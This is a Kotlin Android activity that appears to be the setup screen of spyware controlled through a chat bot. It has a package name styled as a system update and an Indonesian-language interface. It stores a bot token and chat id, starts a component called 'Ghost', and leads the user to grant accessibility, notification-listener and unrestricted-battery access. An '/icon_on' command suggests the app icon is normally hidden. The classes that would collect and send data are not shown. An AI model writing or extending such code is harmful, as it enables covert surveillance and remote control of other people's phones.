package com.sys.upd
import android.app.Activity
import android.os.Bundle
import android.provider.Settings
import android.widget.*

class Main : Activity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val l = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(48,96,48,48) }
        val tok = EditText(this).apply { hint = "token bot"; setText(Cfg.token(this)) }
        val cid = EditText(this).apply { hint = "chat id kamu"; setText(if (Cfg.chat(this) == 0L) "" else "${Cfg.chat(this)}") }
        val stat = TextView(this)
        fun save() {
            val t = tok.text.toString().trim()
            val i = cid.text.toString().trim().toLongOrNull() ?: 0L
            if (t.isNotEmpty() && i != 0L) { Cfg.save(this, t, i); Ghost.up(this); stat.text = "tersimpan" }
            else stat.text = "isi token & chat id"
        }
        l.addView(TextView(this).apply { text = "Setup" })
        l.addView(tok); l.addView(cid)
        l.addView(Button(this).apply { text = "Simpan & jalankan"; setOnClickListener { save() } })
        l.addView(Button(this).apply { text = "Izin notifikasi"; setOnClickListener {
            if (android.os.Build.VERSION.SDK_INT >= 33) requestPermissions(arrayOf("android.permission.POST_NOTIFICATIONS"), 1) } })
        l.addView(Button(this).apply { text = "Baterai tanpa batas"; setOnClickListener {
            startActivity(android.content.Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                android.net.Uri.parse("package:$packageName"))) } })
        l.addView(Button(this).apply { text = "Aktifkan aksesibilitas"; setOnClickListener {
            startActivity(android.content.Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) } })
        l.addView(Button(this).apply { text = "Aktifkan akses notifikasi"; setOnClickListener {
            startActivity(android.content.Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")) } })
        l.addView(Button(this).apply { text = "Tampilkan ikon"; setOnClickListener { Cmd.run(this, "/icon_on") } })
        l.addView(stat)
        setContentView(ScrollView(this).apply { addView(l) })
        if (Cfg.token(this).isNotEmpty()) Ghost.up(this)
    }
}